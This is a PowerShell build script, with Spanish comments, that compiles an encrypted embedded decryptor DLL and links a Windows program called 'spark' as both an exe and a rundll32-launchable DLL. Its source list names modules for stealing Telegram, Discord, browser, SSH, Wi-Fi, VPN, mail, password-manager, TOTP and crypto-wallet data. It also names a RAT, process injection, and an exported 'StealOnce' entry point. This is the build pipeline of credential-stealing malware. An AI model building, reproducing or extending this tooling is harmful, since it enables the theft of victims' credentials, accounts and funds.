$ErrorActionPreference = "Stop"
$root = Split-Path -Parent $MyInvocation.MyCommand.Path
Set-Location $root
New-Item -ItemType Directory -Path "$root\build" -Force | Out-Null
# 1. abdec.dll (fuente de la DLL embebida cifrada)
cmd /c '"C:\Program Files\Microsoft Visual Studio\2022\Community\VC\Auxiliary\Build\vcvars64.bat" >nul && cd /d "$root" && cl /nologo /LD /O1 /guard:cf /EHsc /std:c++17 /Isrc src\abdec\abdec.cpp /Fo:build\ /Fe:build\abdec.dll /link ole32.lib oleaut32.lib advapi32.lib /IMPLIB:build\abdec.lib'
# 2. Cifrar abdec.dll -> build/abdec_blob.cpp (array kAbdec embebido en el exe)
& powershell -NoProfile -ExecutionPolicy Bypass -File "$root\tools\enc_abdec.ps1" `
  -In "$root\build\abdec.dll" -Out "$root\build\abdec_blob.cpp"
$common = @(
  "src/utils/str.cpp", "src/utils/url.cpp", "src/utils/crypto.cpp",
  "src/net/http.cpp", "src/net/multipart.cpp",
  "src/modules/sysinfo.cpp", "src/modules/geo.cpp", "src/modules/clipboard.cpp",
  "src/modules/screenshot.cpp", "src/modules/minidb.cpp",   "src/modules/minijson.cpp",
  "src/modules/package.cpp",
  "src/modules/appbound.cpp", "src/modules/inject.cpp", "src/modules/fhandle.cpp", "src/modules/browser.cpp", "src/modules/gecko.cpp", "src/modules/report.cpp",
  "src/modules/dtoken.cpp",
  "src/modules/tgsteal.cpp", "src/modules/telegram.cpp", "src/modules/discord.cpp",
  "src/modules/ssh.cpp", "src/modules/crypto.cpp", "src/modules/exodus.cpp", "src/modules/gaming.cpp",
  "src/modules/wifi.cpp", "src/modules/vpn.cpp", "src/modules/mail.cpp", "src/modules/passman.cpp", "src/modules/totp.cpp", "src/modules/corp.cpp", "src/modules/files.cpp", "src/modules/stealpass.cpp", "src/modules/rat.cpp",
  "build/abdec_blob.cpp"
)
$libs = "-lwinhttp", "-lgdiplus", "-lgdi32", "-luser32", "-ladvapi32", "-lws2_32", "-liphlpapi", "-lole32", "-loleaut32", "-lcrypt32", "-lbcrypt", "-lrstrtmgr", "-lpsapi"
$exeSrc = @("src/main.cpp") + $common
$dllSrc = @("src/dllmain.cpp", "src/sparkdll.def") + $common
& g++ -O2 -std=c++17 -DUNICODE -D_UNICODE -o build/spark.exe `
  $exeSrc $libs `
  -static-libstdc++ -static-libgcc -s
# DLL: rundll32 spark.dll,Run  |  rundll32 spark.dll,StealOnce
& g++ -O2 -std=c++17 -DUNICODE -D_UNICODE -shared -o build/spark.dll `
  $dllSrc $libs `
  -static-libstdc++ -static-libgcc -s
Get-Item "$root\build\spark.exe","$root\build\spark.dll","$root\build\abdec.dll" | Select-Object FullName, Length
